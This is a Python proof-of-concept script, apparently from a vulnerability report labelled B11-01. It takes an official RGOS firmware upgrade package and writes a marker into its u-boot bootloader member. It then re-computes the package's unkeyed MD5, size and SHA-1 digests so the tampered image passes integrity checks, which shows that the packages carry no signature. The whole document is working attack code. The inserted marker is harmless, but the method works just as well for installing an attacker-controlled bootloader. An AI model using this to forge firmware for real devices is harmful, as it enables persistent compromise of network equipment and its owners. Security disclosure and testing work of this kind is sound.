#!/usr/bin/env python3
"""B11-01 -- craft unsigned (tampered) RGOS upgrade packages from the official one.

    python3 -I build_poc.py <official install.bin> <outdir>

<outdir>/poc_lazy.bin        payload re-packed with a marker inside the bootloader
                             member; headers left untouched (stale digests)
<outdir>/poc_restamped.bin   same payload, every *unkeyed* digest in the package
                             re-computed by the "attacker" (payload MD5, SIZE,
                             per-file MD5, header SHA-1).  No key is needed.
Neither package carries a signature tag, exactly like the official release.
"""
import gzip, hashlib, os, struct, sys

MARKER = b"B11-01 POC: attacker-controlled u-boot replaces the vendor bootloader"

def hdr(blob, off):
    magic, nindex, hsize = struct.unpack(">8sII", blob[off:off + 16])
    assert magic[:4] == b"\x8e\xad\xe8\x01", magic
    store = off + 16 + 16 * nindex
    tags = {}
    for i in range(nindex):
        tag, typ, toff, cnt = struct.unpack(">IIiI", blob[off + 16 + 16 * i: off + 32 + 16 * i])
        tags[tag] = (typ, store + toff, cnt)
    return tags, store, store + hsize

def main():
    src, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    blob = open(src, "rb").read()
    sig, _, sigend = hdr(blob, 96)
    hdr_start = (sigend + 7) & ~7
    main_tags, _, hend = hdr(blob, hdr_start)
    payload_off = hend
    raw = bytearray(gzip.decompress(blob[payload_off:]))

    # locate the bootloader member inside the cpio (newc) stream and plant the marker
    off, ub_off, ub_size = 0, None, None
    while True:
        assert raw[off:off + 6] == b"070701"
        f = [int(raw[off + 6 + 8 * i: off + 14 + 8 * i], 16) for i in range(13)]
        size, namesize = f[6], f[11]
        name = bytes(raw[off + 110: off + 110 + namesize - 1]).decode()
        data = (off + 110 + namesize + 3) & ~3
        if name == "TRAILER!!!":
            break
        if name.endswith("u-boot-nbr900e-emmc.bin"):
            ub_off, ub_size = data, size
            target = ub_off + 0x800                      # keep the image header, stamp 0x800.. into it
            raw[target: target + len(MARKER)] = MARKER
            print("member %-26s data@%d size=%d  -> marker written at member offset 0x800" % (name, ub_off, size))
        off = (data + size + 3) & ~3
    assert ub_off is not None
    new_payload = gzip.compress(bytes(raw), compresslevel=9, mtime=0)
    lazy = blob[:payload_off] + new_payload
    open(os.path.join(out, "poc_lazy.bin"), "wb").write(lazy)

    # -- re-stamp every unkeyed digest (what a real attacker does before shipping) --
    restamp = bytearray(lazy)
    typ, p, cnt = sig[1004]
    restamp[p: p + 16] = hashlib.md5(new_payload).digest()          # RPMSIGTAG_MD5 (payload)
    typ, p, cnt = sig[1000]
    restamp[p: p + 4] = struct.pack(">I", len(lazy))                # RPMSIGTAG_SIZE
    typ, p, cnt = sig[269]
    old_sha1 = bytes(restamp[p: p + 40])
    # per-file digests live in the main header as fixed-length hex strings
    typ, fp, cnt = main_tags[1035]
    names_typ, np_, ncnt = main_tags[1117]
    names = bytes(blob[np_: np_ + 600]).split(b"\0")[:cnt]
    old_md5 = None
    for i, n in enumerate(names):
        if n == b"u-boot-nbr900e-emmc.bin":
            fp_i = fp + i * 33
            old_md5 = bytes(blob[fp_i: fp_i + 32])
            restamp[fp_i: fp_i + 32] = hashlib.md5(bytes(raw[ub_off: ub_off + ub_size])).hexdigest().encode()
            print("FILEMD5S[%d] %s: %s -> %s" % (i, n.decode(), old_md5.decode(), hashlib.md5(bytes(raw[ub_off: ub_off + ub_size])).hexdigest()))
    # header SHA-1 is stored in the signature header, which is *before* the header it covers
    assert blob.count(old_sha1) == 1 and blob.count(old_md5) == 1, (blob.count(old_sha1), blob.count(old_md5))
    new_sha1 = hashlib.sha1(bytes(restamp[hdr_start:hend])).hexdigest().encode()
    p = lazy.index(old_sha1)
    restamp[p: p + 40] = new_sha1
    open(os.path.join(out, "poc_restamped.bin"), "wb").write(restamp)
    for n in ("poc_lazy.bin", "poc_restamped.bin"):
        b = open(os.path.join(out, n), "rb").read()
        print("%-20s %d bytes  sha256=%s" % (n, len(b), hashlib.sha256(b).hexdigest()))

if __name__ == "__main__":
    main()
